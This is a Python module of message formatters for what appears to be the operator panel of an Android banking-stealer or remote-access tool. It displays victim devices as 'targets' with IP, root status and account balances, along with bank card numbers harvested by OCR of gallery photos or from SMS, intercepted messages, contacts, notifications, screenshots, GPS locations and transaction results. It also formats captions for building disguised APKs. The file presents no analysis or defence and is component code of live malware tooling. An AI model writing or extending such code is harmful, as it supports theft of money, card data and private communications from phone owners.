from html import escape as _esc


def esc(s):
    if s is None:
        return ""
    return _esc(str(s))


def fmt_num(n):
    if n is None:
        return "0"
    try:
        return f"{int(n):,}"
    except Exception:
        return str(n)


# ==================== Main formatted blocks ====================

def fmt_target(t):
    s = "🟢" if t.get("status") == "online" else "🔴"
    return (
        f"{s} <b>{esc(t.get('device_name', '?'))}</b>\n"
        f"📱 {esc(t.get('manufacturer', ''))} {esc(t.get('model', ''))}\n"
        f"🤖 Android: {esc(t.get('android_version', '?'))}\n"
        f"🌐 IP: <code>{esc(t.get('ip_address', '?'))}</code>\n"
        f"💰 {fmt_num(t.get('total_balance', 0))} ریال\n"
        f"🔋 باتری: {t.get('battery_level', 0)}%{(' ⚡' if t.get('is_charging') else '')}\n"
        f"🕐 آخرین: {esc(t.get('last_seen', '?'))}"
    )


def fmt_target_short(t):
    s = "🟢" if t.get("status") == "online" else "🔴"
    name = esc(t.get("device_name", "?"))[:20]
    return f"{s} {name} — 🔋{t.get('battery_level', 0)}%"


def fmt_device_info(t):
    return (
        f"📱 <b>اطلاعات دستگاه</b>\n"
        f"━━━━━━━━━━━━━━━\n"
        f"📲 {esc(t.get('manufacturer', ''))} {esc(t.get('model', ''))}\n"
        f"🏷️ {esc(t.get('device_name', '?'))}\n"
        f"🤖 Android: {esc(t.get('android_version', '?'))} (SDK {t.get('sdk_version', '?')})\n"
        f"🌐 IP: <code>{esc(t.get('ip_address', '?'))}</code>\n"
        f"📶 اپراتور: {esc(t.get('operator', '?'))}\n"
        f"🔋 باتری: {t.get('battery_level', 0)}%{(' ⚡' if t.get('is_charging') else '')}\n"
        f"💾 حافظه: {fmt_num(t.get('storage_free', 0))}/{fmt_num(t.get('storage_total', 0))}\n"
        f"🧠 RAM: {fmt_num(t.get('ram_free', 0))}/{fmt_num(t.get('ram_total', 0))}\n"
        f"🛡️ Root: {'✅ بله' if t.get('is_rooted') else '❌ خیر'}\n"
        f"🕐 آخرین: {esc(t.get('last_seen', '?'))}"
    )


def fmt_card(c):
    num = c.get("card_number", "?")
    if len(num) >= 16:
        masked = num[:4] + "-" + num[4:8] + "-****-" + num[-4:]
    else:
        masked = num
    src_raw = c.get("source", "")
    if src_raw in ("ocr", "ocr_gallery"):
        src = "🔍 OCR"
    elif src_raw == "sms":
        src = "📱 SMS"
    else:
        src = src_raw or "?"
    return (
        f"💳 <b>{esc(masked)}</b>\n"
        f"🏦 {esc(c.get('bank_name', '?'))}\n"
        f"👤 {esc(c.get('holder_name', '?'))}\n"
        f"📎 منبع: {src}"
    )


def fmt_photo(p):
    card = "💳 کارت‌دار!" if p.get("has_card_data") else "📷 عکس"
    loc = ""
    if p.get("latitude"):
        loc = f"\n📍 {p['latitude']},{p['longitude']}"
    return (
        f"🖼️ <b>{esc(p.get('file_name', '?'))}</b>\n"
        f"📏 {fmt_num((p.get('file_size', 0) or 0) // 1024)} KB\n"
        f"{card}{loc}"
    )


def fmt_msg(m):
    d = "📥" if m.get("direction") == "in" else "📤"
    content = (m.get("content") or "")[:200]
    return f"{d} <code>{esc(m.get('phone_number', '?'))}</code>\n{esc(content)}"


def fmt_stats(s):
    total_tx = s.get("total_transactions", 0)
    success = s.get("success_transactions", 0)
    failed = s.get("failed_transactions", 0)
    pending = s.get("pending_transactions", 0)
    return (
        f"📊 <b>آمار کلی</b>\n"
        f"━━━━━━━━━━━━━━━\n"
        f"📱 دستگاه‌ها: <b>{s.get('total_targets', 0)}</b>\n"
        f"  🟢 آنلاین: {s.get('online_targets', 0)}\n"
        f"  🔴 آفلاین: {s.get('offline_targets', 0)}\n"
        f"💰 موجودی کل: <b>{fmt_num(s.get('total_balance', 0))}</b> ریال\n"
        f"📩 پیام‌ها: {s.get('total_messages', 0)}\n"
        f"💳 کارت‌ها: {s.get('total_cards', 0)}\n"
        f"🏦 اپ‌های بانکی: {s.get('total_bank_apps', 0)}\n"
        f"🖼️ گالری: {s.get('total_gallery', 0)}\n"
        f"💸 تراکنش‌ها: {total_tx} (✅ {success} ❌ {failed} ⏳ {pending})"
    )


def fmt_app(a):
    badge = "🏦" if a.get("is_bank_app") else "📱"
    sys_badge = "⚙️" if a.get("is_system") else ""
    return (
        f"{badge}{sys_badge} <b>{esc(a.get('app_name', '?'))}</b> "
        f"v{esc(a.get('version_name', '?'))}"
    )


def fmt_contact(c):
    fav = "⭐ " if c.get("is_favorite") else ""
    return f"{fav}{esc(c.get('name', '?'))} — <code>{esc(c.get('phone_number', '?'))}</code>"


def fmt_screenshot(s):
    return f"📸 {esc(s.get('file_name', '?'))} — {fmt_num((s.get('file_size', 0) or 0) // 1024)} KB"


def fmt_location(l):
    lat = l.get("latitude", 0)
    lng = l.get("longitude", 0)
    acc = l.get("accuracy", 0)
    text = f"📍 <b>موقعیت</b>\n\n🌐 Lat: {lat}\n🌐 Lng: {lng}\n📏 دقت: {acc}m"
    if lat and lng:
        text += f"\n\n🗺️ <a href=\"https://maps.google.com/?q={lat},{lng}\">نمایش روی نقشه</a>"
    return text


def fmt_transaction(tx):
    status_icon = {"success": "✅", "failed": "❌", "pending": "⏳"}
    icon = status_icon.get(tx.get("status", ""), "❓")
    return (
        f"{icon} <b>{fmt_num(tx.get('amount', 0))} ریال</b>\n"
        f"🔖 Ref: <code>{esc(tx.get('reference_id', '?'))}</code>"
    )


def fmt_notification(n):
    return (
        f"🔔 <b>{esc(n.get('app_name', '?'))}</b>\n"
        f"{esc(n.get('title', '?'))}: {esc((n.get('text') or '')[:100])}"
    )


def fmt_alert(a):
    return f"🚨 <b>{esc(a.get('title', '?'))}</b>\n{esc(a.get('message', '?'))}"


def fmt_apk_view(a, index=None):
    fn = a.get("file_name") or a.get("filename") or "?"
    size = a.get("file_size") or a.get("size") or 0
    prefix = f"<b>#{index + 1}</b> " if index is not None else ""
    return (
        f"{prefix}📦 <code>{esc(fn)}</code>\n"
        f"📏 {fmt_num(size // 1024)} KB\n"
        f"🏷️ v{esc(a.get('version_name', '?'))} ({a.get('version_code', '?')})\n"
        f"📦 {esc(a.get('package_name', '?'))}"
    )


def fmt_template_view(t, index=None):
    prefix = f"<b>#{index + 1}</b> " if index is not None else ""
    size = t.get("size") or t.get("file_size") or 0
    return (
        f"{prefix}📋 <b>{esc(t.get('name', '?'))}</b>\n"
        f"📏 {fmt_num(size // 1024)} KB"
    )


def fmt_build_caption(app_name, file_name, size_bytes, package, template_name=""):
    size_kb = size_bytes // 1024
    size_mb = size_bytes / (1024 * 1024)
    size_str = f"{size_mb:.2f} MB" if size_mb >= 1 else f"{size_kb} KB"
    return (
        f"🎮 <b>{esc(app_name)}</b>\n"
        f"📄 <code>{esc(file_name)}</code>\n"
        f"📏 {size_str}\n"
        f"🏷️ <code>{esc(package)}</code>"
    )


def fmt_build_error(error, max_len=900):
    if not error:
        return "❌ خطای ناشناخته"
    err_str = str(error)
    if len(err_str) > max_len:
        err_str = err_str[:max_len] + "..."
    return f"❌ <b>Build ناموفق</b>\n\n<code>{esc(err_str)}</code>"


def fmt_filename_preview(name):
    if not name:
        return "⚡ خودکار"
    return f"📝 <code>{esc(name)}.apk</code>"


def fmt_caption_preview(text):
    if not text:
        return "(خودکار)"
    return f"┌───────────────────┐\n│ {text}\n└───────────────────┘"


def fmt_confirm(question):
    return f"❓ <b>{esc(question)}</b>"


def fmt_balance_line(t):
    e = "🟢" if t.get("status") == "online" else "🔴"
    return f"{e} {esc(t.get('device_name', '?'))} — {fmt_num(t.get('total_balance', 0))}"
